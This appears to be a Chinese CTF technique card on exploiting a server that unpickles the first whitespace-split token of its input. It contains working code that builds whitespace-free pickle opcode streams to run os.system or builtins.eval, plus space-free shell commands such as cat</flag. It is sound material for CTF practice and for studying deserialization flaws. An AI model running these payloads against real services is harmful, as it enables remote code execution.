---
id: pickle-whitespace-free-opcode-stream
name: pickle.loads(input().split()[0]) 型入口：手工拼无空白 opcode 流，别用 pickle.dumps
description: 服务端 pickle.loads(input().split()[0].encode()) 时，pickle.dumps 产物必含 0x0a/0x20 被 split 截断；用 SHORT_BINUNICODE+STACK_GLOBAL+REDUCE 手工拼无空白流，并区分「解析成功无回显」与「未执行」。
tags: [misc, harvested]
stage: search
domain: [misc]
phase: expert
source: harvested
imported_at: 2026-12-08
---

# pickle.loads(input().split()[0]) 型入口：手工拼无空白 opcode 流，别用 pickle.dumps

## 触发信号
- 服务端 traceback 直接暴露入口：`pickle.loads(input("pickle: ").split()[0].encode())`（或 `sys.stdin.readline().split()[0]`）。
- 任何「正常」pickle 都失败，且报错随编码方式变化，这是本卡要拦住的循环：
  - 发 hex 文本 `8004950a...` → `invalid load key, '8'`（服务端把 ASCII 字符 `'8'` 当 opcode）；
  - 发 base64 `gAWVCgAAAA...` → `pickle data was truncated`（`=` 或长度被 split 吃掉）；
  - 发 protocol 0 文本 `I1\n.` → `pickle data was truncated`（`\n` 是空白，`split()[0]` 只留 `I1`）；
  - 发 `pickle.dumps(obj, protocol=2)` 的原始字节 → 同样 truncated。
- 团队开始反复换 base64/hex/protocol 0/1/2 重发同一 payload，supervisor 报 `same request N× — response unchanged`。

## 步骤
1. **先判定「空白字节」是唯一约束**。`split()` 无参按任意空白切分，Python 的空白集合是 6 个字节：`b' \t\n\r\x0b\x0c'`（0x20 0x09 0x0a 0x0d 0x0b 0x0c）。payload 里出现任何一个，`split()[0]` 就把它后面的全部丢掉。
2. **验证 `pickle.dumps` 必然违规**（这是关键认知，别指望调 protocol 能救）：
   ```python
   import pickle, os
   class E:
       def __reduce__(self): return (os.system, ('echo PWNED',))
   q = pickle.dumps(E(), protocol=2)
   WS = b' \t\n\r\x0b\x0c'
   print(any(c in WS for c in q), q.hex())
   # True 800263706f7369780a73797374656d0a7100580a0000006563686f2050574e454471018571025271032e
   ```
   违规点：`GLOBAL` opcode `0x63` 的模块名/函数名以 `\n`(0x0a) 分隔；`BINUNICODE` 的 4 字节长度里常含 `0x0a`；命令串里的空格 `0x20`。protocol 0/1 更糟（`I1\n.` 本身就带换行）。
3. **手工拼 opcode 流**，只用不含空白字节的 opcode：
   | 用途 | opcode | 说明 |
   |---|---|---|
   | 协议头 | `\x80\x04` | PROTO 4 |
   | 短字符串 | `\x8c` + 1 字节长度 + utf8 | SHORT_BINUNICODE，长度 <256 时无 4 字节长度字段，避开 0x0a |
   | 取全局 | `\x93` | STACK_GLOBAL：从栈上取「模块名、属性名」两个 str，**替代 `c` GLOBAL 的 `\n` 分隔** |
   | 元组 | `\x85` | TUPLE1（单元素参数元组） |
   | 调用 | `\x52` | REDUCE |
   | 结束 | `\x2e` | STOP |
   | 分帧（可选） | `\x95` + 8 字节小端长度 | FRAME，长度字段可能含 0x0a，**能省就省** |
   ```python
   WS = b' \t\n\r\x0b\x0c'
   def build(mod, name, arg):
       body  = b'\x8c'+bytes([len(mod)])+mod.encode()
       body += b'\x8c'+bytes([len(name)])+name.encode()
       body += b'\x93'                                   # STACK_GLOBAL
       body += b'\x8c'+bytes([len(arg)])+arg.encode()
       body += b'\x85\x52'                               # TUPLE1 + REDUCE
       return b'\x80\x04'+body+b'\x2e'
   p = build('builtins','eval','print(open("/etc/hosts").read()[:20])')
   print(len(p), any(c in WS for c in p), p.hex())
   # 70 False 8004953a...（无 FRAME 版本更短）
   ```
4. **本地先自证 payload 合法**：`pickle.loads(p)` 必须真的执行（本次返回 `##\n# Host Database #\n`），再投远程。本地能跑通 = opcode 流语法正确，远程失败就只剩「入口语义」问题。
5. **命令串里不能有空格**：`cat /flag` 的 0x20 会被 split 截断。改用 `cat</flag`、`cat${IFS}/flag`、`sh</flag`，或干脆走 `builtins.eval` 传 Python 表达式（`open("/flag").read()` 无空格）。
6. **投递用 hex**（`send_input(hex=...)`），让工具把字节还原成原始二进制；**不要**把 hex 字符串当 text 发（服务端会把它当 pickle 字节流，报 `invalid load key, '8'`）。
7. **区分「解析成功但无回显」与「没执行」**：
   - 回显只有 `pickle: ` 且**没有 traceback** → `pickle.loads` 成功返回，payload 已被反序列化（`os.system` 的 stdout 不回到 socket 是正常的）；
   - 回显带 `UnpicklingError` / `UnicodeEncodeError` → 根本没进 `loads`，先修 payload 形态。
   判据是「有没有 traceback」，不是「有没有输出」。

## 证据
- 服务端 traceback 原文：`File "/app/run", line 3, in <module> pickle.loads(input("pickle: ").split()[0].encode())`。
- `pickle.dumps(E(), protocol=2)` → `800263706f7369780a73797374656d0a7100580a0000006563686f2050574e454471018571025271032e`，`any(c in WS)` 为 True（0x0a 出现在 GLOBAL 分隔符与 BINUNICODE 长度里）。
- 手工流 `build('builtins','eval','print(open("/etc/hosts").read()[:20])')` → 70 字节，`any(c in WS)` 为 **False**，本地 `pickle.loads` 返回 `##\n# Host Database #\n`。
- 远程投递该 hex → 回显 `pickle: ` 且无 traceback（对比：投 `80024b012e` 同样无 traceback，投 `I1\n.` 报 truncated）。

## 坑
- **别用 base64**：`=` 填充与 `+`/`/` 不是问题，问题是服务端不做 base64 解码，它把 base64 文本当 pickle 字节流，必然 `truncated` 或 `invalid load key`。
- **别用 hex 文本**：`invalid load key, '8'` 就是「服务端把 ASCII '8' 当 opcode」的铁证，说明它要的是原始字节。
- **别用 protocol 0**：`I1\n.` 的换行是 opcode 语法的一部分，`split()` 必然截断，protocol 0 在这类入口下**结构性不可用**。
- **FRAME 的 8 字节长度字段是隐藏雷区**：长度小端表示里只要有一个字节是 0x0a/0x20 就废；能不用 FRAME 就不用（protocol 4 允许无 FRAME 的流）。
- **`\x8c` 的长度字节也要查**：模块名/函数名/参数长度若恰好是 0x0a(10)、0x20(32)、0x09、0x0d 等，长度字节本身就是空白 → 换写法（如把 `os` 换成 `posix`、把命令串加长/缩短 1 字节）避开。
- **`builtins` 不是 `__builtin__`**：Python 3 下 `__builtin__` 不存在，`find_class` 会抛 `ModuleNotFoundError`；用 `builtins`。
- **`os.system` 无回显不是失败**：它的 stdout 继承服务端进程，不回到 socket；要回显就走 `builtins.eval` + `print(...)`，或把结果塞进异常消息。
